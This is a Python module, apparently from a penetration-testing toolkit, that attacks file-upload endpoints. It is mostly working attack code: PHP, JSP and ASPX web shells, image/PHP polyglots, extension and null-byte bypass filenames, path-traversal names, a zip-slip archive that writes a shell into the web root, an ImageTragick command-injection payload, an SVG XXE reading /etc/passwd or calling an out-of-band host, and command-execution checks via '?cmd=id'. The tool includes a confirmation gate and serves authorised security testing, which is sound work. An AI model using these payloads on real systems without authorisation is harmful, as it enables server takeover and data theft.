#!/usr/bin/env python3
"""
fileupload.py - File Upload Attack Module

Covers:
- MIME type / Content-Type bypass
- Double extension attacks (.php.jpg, .php%00.jpg)
- Null byte injection in filename
- Polyglot files (JPEG+PHP, GIF+PHP)
- Path traversal in filename (Content-Disposition)
- Zip slip (zip with ../../ path entries)
- ImageMagick / ImageTragick MVG injection (CVE-2016-3714)
- SVG XXE via upload
- Office document macro / XXE via upload
- Web shell upload and execution verification
- Overwrite sensitive files via upload
- Large file / zip bomb DoS
"""

import requests
import io
import os
import sys
import zipfile
import struct
import base64
import string
import random
import re
from urllib.parse import urljoin
from typing import List, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []
_id = lambda n=8: "".join(random.choices(string.ascii_lowercase, k=n))


def finding(severity, title, url, payload_hint="", evidence=""):
    f = {"module": "fileupload", "severity": severity, "title": title,
         "url": url, "payload_hint": payload_hint, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# Probe Upload Endpoint
# ─────────────────────────────────────────────────────────

UPLOAD_PATHS = [
    "/upload", "/api/upload", "/upload/file", "/api/files",
    "/api/files/upload", "/files/upload", "/media/upload",
    "/image/upload", "/api/image", "/avatar", "/api/avatar",
    "/profile/photo", "/api/profile/photo",
    "/import", "/api/import", "/documents/upload",
    "/attachments", "/api/attachments",
]


def probe_upload_endpoints(base_url: str, session: requests.Session) -> List[str]:
    """Find active file upload endpoints."""
    found = []
    print(f"\033[1;35m[*] Probing upload endpoints: {base_url}\033[0m")
    for path in UPLOAD_PATHS:
        url = urljoin(base_url, path)
        try:
            # Try GET first
            r = session.get(url, verify=False, timeout=6)
            if r.status_code not in [404, 410]:
                found.append(url)
                print(f"   [+] Upload endpoint: {url} ({r.status_code})")
                continue
            # Try OPTIONS
            r2 = session.options(url, verify=False, timeout=6)
            if "POST" in r2.headers.get("Allow", ""):
                found.append(url)
                print(f"   [+] Upload endpoint (OPTIONS): {url}")
        except Exception:
            pass
    return found


# ─────────────────────────────────────────────────────────
# Payload Builders
# ─────────────────────────────────────────────────────────

PHP_WEBSHELL = b'<?php system($_GET["cmd"]); ?>'
PHP_ECHO     = b'<?php echo "PWNED_' + _id().encode() + b'"; ?>'
JSP_WEBSHELL = b'<% out.println(Runtime.getRuntime().exec(request.getParameter("cmd"))); %>'
ASPX_WEBSHELL= b'<%@ Page Language="C#"%><%Response.Write(System.Diagnostics.Process.Start(Request["cmd"]));%>'

# Minimal valid JPEG (1x1 white)
JPEG_HEADER = bytes([
    0xFF, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46,
    0x49, 0x46, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01,
    0x00, 0x01, 0x00, 0x00, 0xFF, 0xDB, 0x00, 0x43,
    0x00, 0x08, 0x06, 0x06, 0x07, 0x06, 0x05, 0x08,
    0x07, 0x07, 0x07, 0x09, 0x09, 0x08, 0x0A, 0x0C,
])
JPEG_FOOTER = bytes([0xFF, 0xD9])

# Minimal valid GIF header
GIF_HEADER = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"

# Minimal valid PNG (1x1 red pixel)
PNG_HEADER = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDATx\x9cc\xf8\x0f\x00\x00\x01\x01\x00\x05\x18\xd8N\x00\x00\x00\x00IEND\xaeB`\x82"


def make_polyglot_jpeg_php() -> bytes:
    """Create a file that is both a valid JPEG and contains PHP code."""
    # PHP in JPEG comment field (0xFFFE)
    comment = PHP_ECHO
    comment_len = len(comment) + 2
    comment_segment = b"\xFF\xFE" + struct.pack(">H", comment_len) + comment
    return JPEG_HEADER + comment_segment + JPEG_FOOTER


def make_polyglot_gif_php() -> bytes:
    """GIF header + PHP payload (classic GIF87a trick)."""
    return GIF_HEADER + b"\n" + PHP_ECHO


def make_svg_xxe(oob_domain: str = None) -> bytes:
    """SVG with XXE payload."""
    if oob_domain:
        target = (str(oob_domain) if str(oob_domain).startswith("http")
                  else f"http://{oob_domain}/svg-xxe")
        xxe_entity = f'<!ENTITY xxe SYSTEM "{target}">'
        xxe_ref = "&xxe;"
    else:
        xxe_entity = '<!ENTITY xxe SYSTEM "file:///etc/passwd">'
        xxe_ref = "&xxe;"
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  {xxe_entity}
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="10">{xxe_ref}</text>
</svg>""".encode()


def make_imagemagick_mvg() -> bytes:
    """ImageTragick (CVE-2016-3714) MVG payload — command injection."""
    return b"""push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/image.jpg"|id; echo ")'
pop graphic-context"""


def make_zip_slip() -> bytes:
    """Create a zip file with path traversal entries (zip slip)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        # Traversal path targeting web root
        zf.writestr("../../../tmp/zipslip_test.txt", "ZIPSLIP_DETECTED")
        zf.writestr("../../var/www/html/shell.php", PHP_WEBSHELL.decode())
        zf.writestr("normal_file.txt", "This is a normal file")
    return buf.getvalue()


def make_zip_bomb() -> bytes:
    """
    Small zip bomb (non-destructive test variant — 1KB → 1MB).
    For detection only, not meant to crash.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("bomb.txt", "A" * (1024 * 1024))
    return buf.getvalue()


# ─────────────────────────────────────────────────────────
# Upload Attack Functions
# ─────────────────────────────────────────────────────────

def try_upload(url: str, session: requests.Session,
               filename: str, content: bytes, content_type: str,
               field: str = "file") -> Optional[requests.Response]:
    """Submit a multipart file upload."""
    try:
        files = {field: (filename, io.BytesIO(content), content_type)}
        r = session.post(url, files=files, verify=False, timeout=15)
        return r
    except Exception as e:
        return None


def check_execution(session: requests.Session, url: str, shell_path: str,
                    probe_id: str, retrieval_base: str = None):
    """Return (mode, url): executed / source / None.

    A response containing the marker *and* ``<?php`` is source disclosure, not
    execution. Only a marker without PHP tags (or ``id`` output) proves code
    ran.
    """
    urls_to_check = []
    if retrieval_base:
        urls_to_check.append(urljoin(retrieval_base, shell_path.lstrip("/")))
    urls_to_check += [
        urljoin(url, shell_path),
        urljoin(url.rsplit("/", 1)[0] + "/uploads/", shell_path.lstrip("/")),
        urljoin(url, f"/uploads/{shell_path}"),
        urljoin(url, f"/files/{shell_path}"),
        urljoin(url, f"/media/{shell_path}"),
        urljoin(url, f"/tmp/{shell_path}"),
        urljoin(url, f"/assets/{shell_path}"),
        urljoin(url, f"/uploads/{shell_path.lstrip('/')}"),
    ]
    for check_url in dict.fromkeys(urls_to_check):
        try:
            r = session.get(check_url, verify=False, timeout=8)
            text = r.text or ""
            if probe_id in text:
                if "<?php" in text or "<?=" in text or "<%" in text:
                    return "source", check_url
                return "executed", check_url
            for param in ("cmd", "c", "exec", "command", "0"):
                r2 = session.get(f"{check_url}?{param}=id", verify=False,
                                 timeout=8)
                if re.search(r"uid=\d+", r2.text or ""):
                    return "executed", check_url
        except Exception:
            pass
    return None, None


def _uploaded_path(resp):
    try:
        data = resp.json()
    except Exception:  # noqa: BLE001
        data = None
    if isinstance(data, dict):
        for key in ("url", "path", "location", "file", "filename"):
            value = data.get(key)
            if isinstance(value, str) and value.startswith("/"):
                return value
            inner = data.get("data")
            if isinstance(inner, dict):
                value = inner.get(key)
                if isinstance(value, str) and value.startswith("/"):
                    return value
    m = re.search(r'["\'](/?[^"\']+\.(?:php\d?|phtml|pht|phar|jspx?|aspx?|ashx))["\']',
                  resp.text or "", re.I)
    return m.group(1) if m else None


def test_mime_bypass(url: str, session: requests.Session, field: str = "file",
                     retrieval_base: str = None, execute: bool = True):
    """Test MIME type / Content-Type bypass for PHP shell upload."""
    print(f"\033[1;35m[*] MIME bypass: {url}\033[0m")

    probe_id = _id()
    php_payload = f'<?php echo "PWNED_{probe_id}"; ?>'.encode()

    # (filename, content_type, description)
    bypass_cases = [
        ("shell.php",         "image/jpeg",          "PHP file with image/jpeg CT"),
        ("shell.php",         "image/png",           "PHP file with image/png CT"),
        ("shell.php",         "image/gif",           "PHP file with image/gif CT"),
        ("shell.php",         "text/plain",          "PHP file with text/plain CT"),
        ("shell.php",         "application/octet-stream", "PHP file with octet-stream CT"),
        ("shell.php.jpg",     "image/jpeg",          "Double ext .php.jpg"),
        ("shell.php.png",     "image/png",           "Double ext .php.png"),
        ("shell.php5",        "image/jpeg",          "php5 extension"),
        ("shell.php7",        "image/jpeg",          "php7 extension"),
        ("shell.phtml",       "image/jpeg",          ".phtml extension"),
        ("shell.pht",         "image/jpeg",          ".pht extension"),
        ("shell.phar",        "image/jpeg",          ".phar extension"),
        ("shell.phps",        "image/jpeg",          ".phps extension"),
        ("shell.phtm",        "image/jpeg",          ".phtm extension"),
        ("shell.shtml",       "image/jpeg",          ".shtml extension"),
        ("shell.cer",         "image/jpeg",          ".cer extension"),
        ("shell.asa",         "image/jpeg",          ".asa extension"),
        ("shell.jsp",         "image/jpeg",          ".jsp extension"),
        ("shell.jspx",        "image/jpeg",          ".jspx extension"),
        ("shell.aspx",        "image/jpeg",          ".aspx extension"),
        ("shell.ashx",        "image/jpeg",          ".ashx extension"),
        ("shell.pHp",         "image/jpeg",          "Mixed case .pHp"),
        ("shell.PHP",         "image/jpeg",          "Uppercase .PHP"),
        ("shell.php ",        "image/jpeg",          "Trailing space in filename"),
        ("shell.php.",        "image/jpeg",          "Trailing dot in filename"),
        ("shell.php%00.jpg",  "image/jpeg",          "Null byte filename"),
        ("shell.php\x00.jpg", "image/jpeg",          "Raw null byte filename"),
        (".htaccess",         "text/plain",          ".htaccess override"),
    ]

    for filename, ct, desc in bypass_cases:
        content = php_payload
        if ".jsp" in filename:
            content = f'<% out.print("PWNED_{probe_id}"); %>'.encode()
        elif ".aspx" in filename or ".ashx" in filename:
            content = (f'<%@ Page Language="C#" %>'
                       f'<% Response.Write("PWNED_{probe_id}"); %>').encode()
        elif ".htaccess" in filename:
            content = b"AddType application/x-httpd-php .jpg\n"

        r = try_upload(url, session, filename, content, ct, field=field)
        if r is None:
            continue

        status = r.status_code
        body = r.text

        shell_path = _uploaded_path(r)
        if status in [200, 201] and shell_path:
            mode, exec_url = (None, None)
            if execute:
                mode, exec_url = check_execution(session, url, shell_path,
                                                 probe_id, retrieval_base)
            if mode == "executed":
                finding("CRITICAL", f"Web shell uploaded and executed: {desc}",
                        url, f"filename={filename}, ct={ct}",
                        f"Executed at: {exec_url}")
            elif mode == "source":
                finding("HIGH", f"Uploaded PHP source readable (no execution): {desc}",
                        url, f"filename={filename}, ct={ct}",
                        f"Source at: {exec_url}")
            else:
                finding("HIGH", f"File upload accepted (potential bypass): {desc}",
                        url, f"filename={filename}, ct={ct}", f"Path: {shell_path}")
        elif status in [200, 201] and "success" in body.lower():
            finding("MEDIUM", f"Upload accepted without confirmed path: {desc}",
                    url, f"filename={filename}", body[:200])


def test_polyglot_upload(url: str, session: requests.Session):
    """Test polyglot file uploads (valid image + PHP code)."""
    print(f"\033[1;35m[*] Polyglot upload: {url}\033[0m")
    probe_id = _id()
    php_tag = f'<?php echo "PWNED_{probe_id}"; ?>'.encode()

    polyglots = [
        ("poly.php.jpg",  JPEG_HEADER + php_tag + JPEG_FOOTER, "image/jpeg", "JPEG+PHP polyglot"),
        ("poly.php.gif",  GIF_HEADER + b"\n" + php_tag,         "image/gif",  "GIF+PHP polyglot"),
        ("poly.php.png",  PNG_HEADER + php_tag,                  "image/png",  "PNG+PHP polyglot"),
    ]

    for filename, content, ct, desc in polyglots:
        r = try_upload(url, session, filename, content, ct)
        if r and r.status_code in [200, 201]:
            path_match = re.search(r'["\']?(/[^\s"\'<>]+)["\']?', r.text)
            if path_match:
                shell_path = path_match.group(1)
                mode, exec_url = check_execution(session, url, shell_path, probe_id)
                if mode == "executed":
                    finding("CRITICAL", f"Polyglot web shell executed: {desc}",
                            url, f"filename={filename}", f"Executed at: {exec_url}")
                elif mode == "source":
                    finding("HIGH", f"Polyglot PHP source readable: {desc}",
                            url, f"filename={filename}", f"Source at: {exec_url}")
                else:
                    finding("HIGH", f"Polyglot file uploaded: {desc}",
                            url, filename, r.text[:200])


def test_path_traversal_upload(url: str, session: requests.Session):
    """Test path traversal in uploaded filename."""
    print(f"\033[1;35m[*] Path traversal upload: {url}\033[0m")

    traversal_names = [
        "../shell.php",
        "../../shell.php",
        "../../../var/www/html/shell.php",
        "../../../../../../var/www/html/shell.php",
        "..\\shell.php",
        "..\\..\\shell.php",
        "....//shell.php",
        "....//....//shell.php",
        "%2e%2e%2fshell.php",
        "%2e%2e/shell.php",
        "..%2fshell.php",
        "..%252fshell.php",
        "..%5c..%5cshell.php",
        "..%c0%af..%c0%afshell.php",
        "/var/www/html/shell.php",
        "../../../tmp/traversal_test.txt",
    ]

    probe_id = _id()
    content = f"TRAVERSAL_{probe_id}".encode()

    for trav_name in traversal_names:
        r = try_upload(url, session, trav_name, content, "text/plain")
        if r and r.status_code in [200, 201]:
            # Check if file ended up at traversed path
            test_url = urljoin(url, "/shell.php")
            try:
                r2 = session.get(test_url, verify=False, timeout=5)
                if probe_id in r2.text:
                    finding("CRITICAL",
                            f"Path traversal in filename succeeded: {trav_name}",
                            url, trav_name, f"File accessible at: {test_url}")
                    return
            except Exception:
                pass
            finding("MEDIUM",
                    f"Server accepted traversal filename: {trav_name}",
                    url, trav_name, r.text[:200])


def test_zip_slip(url: str, session: requests.Session):
    """Test zip slip via archive upload."""
    print(f"\033[1;35m[*] Zip slip: {url}\033[0m")

    zip_data = make_zip_slip()
    zip_endpoints = [url]

    # Also try common archive upload paths
    for suffix in ["/extract", "/import", "/restore"]:
        zip_endpoints.append(urljoin(url.rsplit("/", 1)[0], suffix))

    for endpoint in zip_endpoints[:3]:
        for filename in ["archive.zip", "upload.zip", "backup.zip"]:
            r = try_upload(endpoint, session, filename, zip_data, "application/zip",
                           field="file")
            if r and r.status_code in [200, 201]:
                # Check if extraction happened
                try:
                    r2 = session.get(urljoin(endpoint, "/zipslip_test.txt"),
                                     verify=False, timeout=5)
                    if "ZIPSLIP_DETECTED" in r2.text:
                        finding("CRITICAL", "Zip slip: traversal path extracted to /tmp",
                                endpoint, "archive.zip with ../../tmp/zipslip_test.txt",
                                r2.text[:200])
                        return
                except Exception:
                    pass
                finding("MEDIUM",
                        "Zip archive upload accepted — test for zip slip manually",
                        endpoint, filename, r.text[:200])


def test_imagemagick(url: str, session: requests.Session, oob_domain: str = None,
                     oob=None):
    """Test ImageTragick (CVE-2016-3714) via MVG/MSL upload."""
    print(f"\033[1;35m[*] ImageMagick test: {url}\033[0m")

    mvg_payload = make_imagemagick_mvg()
    token = None
    if oob is not None:
        token = oob.token("imagemagick")
        target = oob.url(token)
    elif oob_domain:
        target = f"https://{oob_domain}/imagemagick"

    if oob is not None or oob_domain:
        mvg_payload = f"""push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 '{target}'
pop graphic-context""".encode()

    # Various ImageMagick vector formats
    formats = [
        ("exploit.mvg", "image/x-portable-graymap", "MVG"),
        ("exploit.msl", "image/x-portable-graymap", "MSL"),
        ("exploit.svg", "image/svg+xml",             "SVG"),
        ("exploit.eps", "application/postscript",    "EPS"),
        ("exploit.pdf", "application/pdf",           "PDF-based"),
    ]

    for filename, ct, label in formats[:2]:
        r = try_upload(url, session, filename, mvg_payload, ct)
        if r:
            body = r.text
            # Look for command output or error patterns
            if re.search(r"uid=\d+", body):
                finding("CRITICAL", f"ImageTragick RCE via {label}",
                        url, filename, body[:300])
            elif any(x in body.lower() for x in
                     ["convert", "imagemagick", "magick", "delegate"]):
                finding("MEDIUM",
                        f"ImageMagick processing error — potential {label} vector",
                        url, filename, body[:200])
            if oob_domain and oob is None:
                print(f"   [OOB] ImageMagick payload sent — check {oob_domain}")
    if oob is not None:
        hit = oob.wait(token, timeout=10)
        if hit:
            finding("CRITICAL", "ImageMagick SSRF confirmed via OOB", url,
                    "MVG image fetch", repr(hit)[:400])


def test_svg_xxe_upload(url: str, session: requests.Session,
                        oob_domain: str = None, oob=None):
    """Upload SVG with XXE payload."""
    print(f"\033[1;35m[*] SVG XXE upload: {url}\033[0m")

    token = None
    if oob is not None:
        token = oob.token("svg-xxe")
        svg_payload = make_svg_xxe(oob.url(token))
    else:
        svg_payload = make_svg_xxe(oob_domain)

    for filename in ["image.svg", "photo.svg", "icon.svg"]:
        r = try_upload(url, session, filename, svg_payload, "image/svg+xml")
        if r and r.status_code in [200, 201]:
            body = r.text
            # Check for passwd file content
            if re.search(r"root:.*:0:0", body):
                finding("CRITICAL", "SVG XXE: /etc/passwd contents in response",
                        url, filename, body[:500])
            elif oob_domain and oob is None:
                print(f"   [OOB] SVG XXE payload sent — check {oob_domain}")
            elif oob is None:
                finding("LOW", "SVG upload accepted — test for XXE manually",
                        url, filename, r.text[:200])

    if oob is not None:
        hit = oob.wait(token, timeout=10)
        if hit:
            finding("CRITICAL", "SVG XXE confirmed via OOB", url,
                    "SVG external entity", repr(hit)[:400])


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, oob_domain: str = None,
        upload: str = None, oob=None):
    """State-changing module: requires an explicit --upload config.

    {
      "confirm": true,
      "allow_state_change": true,
      "endpoints": [
        {"url": "/api/upload", "field": "file", "retrieval": "/uploads/",
         "execute": true}
      ]
    }
    """
    if not upload:
        # Still perform the reachability probe so dead targets are reported
        # correctly; no upload is sent without a config.
        session = requests.Session()
        session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
        for base_url in targets:
            ok, reason = probe_reachable(session, base_url)
            if not ok:
                unreachable_report(__name__, base_url, reason)
            else:
                print("[SKIP] fileupload: no --upload config "
                      "(uploads are state-changing)", flush=True)
        return []
    try:
        import json
        with open(upload) as fh:
            cfg = json.load(fh)
    except Exception as e:  # noqa: BLE001
        print(f"[ERROR] fileupload: cannot read config: {e}", flush=True)
        return []
    if cfg.get("confirm") is not True or cfg.get("allow_state_change") is not True:
        print("[REFUSE] fileupload: confirm and allow_state_change must be true",
              flush=True)
        return []

    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    session.headers.update(cfg.get("headers") or {})

    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\n\033[1;35m[*] File Upload → {base_url}\033[0m")
        specs = cfg.get("endpoints") or []
        if not specs:
            print("[SKIP] fileupload: config has no endpoints", flush=True)
            continue

        for spec in specs[:10]:
            path = spec.get("url") or spec.get("path") or "/upload"
            url = path if path.startswith(("http://", "https://")) else urljoin(base_url, path)
            field = spec.get("field", "file")
            retrieval = spec.get("retrieval")
            if retrieval:
                retrieval = (retrieval if retrieval.startswith(("http://", "https://"))
                             else urljoin(base_url, retrieval))
            execute = spec.get("execute", True)
            test_mime_bypass(url, session, field=field, retrieval_base=retrieval,
                             execute=execute)
            test_polyglot_upload(url, session)
            test_path_traversal_upload(url, session)
            test_zip_slip(url, session)
            test_imagemagick(url, session, oob_domain=oob_domain, oob=oob)
            test_svg_xxe_upload(url, session, oob_domain=oob_domain, oob=oob)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    oob = None  # Set to your interactsh/Burp Collaborator domain
    results = run(targets, oob_domain=oob)
    print(f"\n[+] {len(results)} findings")
